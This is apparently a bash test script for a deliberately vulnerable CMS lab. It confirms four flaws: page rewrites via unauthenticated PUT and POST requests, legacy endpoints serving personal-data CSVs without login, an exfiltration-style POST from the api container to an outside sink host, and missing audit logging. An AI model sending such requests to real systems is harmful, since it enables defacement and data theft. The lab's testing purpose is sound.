#!/usr/bin/env bash
# main ブランチ（脆弱性のある構成）で4つの問題が再現することを確かめる。
# 1件でも期待どおりでなければ終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21200}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="jusnity-cms-update-lab"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

fail() { echo "FAIL: $*" >&2; exit 1; }

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")==sys.argv[1] and d.get("pages_seeded")==3 else 1)' "$SERVICE_ID" 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
[[ "$ready_ok" -eq 1 ]] || { echo "ERROR: ${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)" >&2; exit 1; }

pre_logs="$(docker compose exec -T db psql -U postgres -d lab_cms -t -A -c "SELECT count(*) FROM cms_audit_logs;")"
[[ "$pre_logs" =~ ^[0-9]+$ ]] || fail "could not read cms_audit_logs count (got '${pre_logs}')"

MARK_API="LABMARK-API-$(python3 -c 'import secrets; print(secrets.token_hex(6))')"
MARK_FORM="LABMARK-FORM-$(python3 -c 'import secrets; print(secrets.token_hex(6))')"

echo "=== [1] Layer 1: page update entrances accept requests without login ==="
payload="$(python3 -c 'import json,sys; print(json.dumps({"title":"お知らせ","body_html":"<p>"+sys.argv[1]+"</p>"}))' "$MARK_API")"
code="$(curl -s -o "$TMP_DIR/put.json" -w '%{http_code}' -m 5 -X PUT -H 'Content-Type: application/json' --data "$payload" "${BASE_URL}/cms/api/pages/news")"
[[ "$code" == "200" ]] || fail "expected unauthenticated PUT /cms/api/pages/news to return 200 on vulnerable main, got ${code}"
curl -fsS -m 5 "${BASE_URL}/pages/news" > "$TMP_DIR/news1.html"
grep -qF "$MARK_API" "$TMP_DIR/news1.html" || fail "public page /pages/news does not show the unauthenticated JSON update"

code="$(curl -s -o "$TMP_DIR/form.json" -w '%{http_code}' -m 5 -X POST \
  --data-urlencode "title=お知らせ" --data-urlencode "body_html=<p>${MARK_FORM}</p>" "${BASE_URL}/cms/edit/news")"
[[ "$code" == "200" ]] || fail "expected unauthenticated POST /cms/edit/news to return 200 on vulnerable main, got ${code}"
curl -fsS -m 5 "${BASE_URL}/pages/news" > "$TMP_DIR/news2.html"
grep -qF "$MARK_FORM" "$TMP_DIR/news2.html" || fail "public page /pages/news does not show the unauthenticated form update"
echo "REPRODUCED Layer 1: both update entrances (JSON API and form) rewrote the public page without any login."

echo "=== [2] Layer 2: unused old program and old application data are still served ==="
curl -fsS -m 5 "${BASE_URL}/legacy/form-export" > "$TMP_DIR/legacy.csv"
curl -fsS -m 5 "${BASE_URL}/files/old_forms/applications_2012.csv" > "$TMP_DIR/old.csv"
python3 - "$TMP_DIR/legacy.csv" "$TMP_DIR/old.csv" <<'PY'
import csv, io, pathlib, sys
legacy = list(csv.DictReader(io.StringIO(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))))
old = list(csv.DictReader(io.StringIO(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))))
if len(legacy) != 6 or legacy[0].get("full_name") != "山田 太郎" or legacy[0].get("phone") != "090-0000-0011":
    sys.exit(f"FAIL: /legacy/form-export expected 6 old entries starting with 山田 太郎, got {len(legacy)}")
if len(old) != 3 or old[0].get("full_name") != "高橋 次郎":
    sys.exit(f"FAIL: /files/old_forms/applications_2012.csv expected 3 rows, got {len(old)}")
print(f"REPRODUCED Layer 2: old export program returned {len(legacy)} entries and the leftover CSV returned {len(old)} rows without login.")
PY

echo "=== [3] Layer 3: the api container can send data to an outside server ==="
egress_json="$(docker compose exec -T api python3 - <<'PY'
import json, urllib.request
req = urllib.request.Request("http://sink:9000/collect", data=b"lab-fictional-bulk-read-sample", method="POST")
try:
    with urllib.request.urlopen(req, timeout=3) as r:
        print(json.dumps({"status": r.status, "body": json.loads(r.read().decode())}))
except Exception as e:
    print(json.dumps({"status": -1, "error": type(e).__name__}))
PY
)" || fail "docker compose exec api failed"
printf '%s' "$egress_json" | python3 -c 'import sys,json; d=json.loads(sys.stdin.read().strip().splitlines()[-1]); sys.exit(0 if d.get("status")==200 and d["body"].get("service")=="jusnity-outside-sink-lab" and d["body"].get("accepted_bytes",0)>0 else 1)' \
  || fail "expected api -> outside sink POST to succeed on vulnerable main, got ${egress_json}"
echo "REPRODUCED Layer 3: api sent sample bytes to the outside sink (${egress_json})."

echo "=== [4] Layer 4: update operations leave no record ==="
post_logs="$(docker compose exec -T db psql -U postgres -d lab_cms -t -A -c "SELECT count(*) FROM cms_audit_logs;")"
[[ "$post_logs" =~ ^[0-9]+$ ]] || fail "could not read cms_audit_logs count (got '${post_logs}')"
[[ "$post_logs" == "$pre_logs" ]] || fail "expected 0 new audit rows on vulnerable main (pre=${pre_logs}, post=${post_logs})"
echo "REPRODUCED Layer 4: 2 page updates were applied and new rows in cms_audit_logs = 0."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
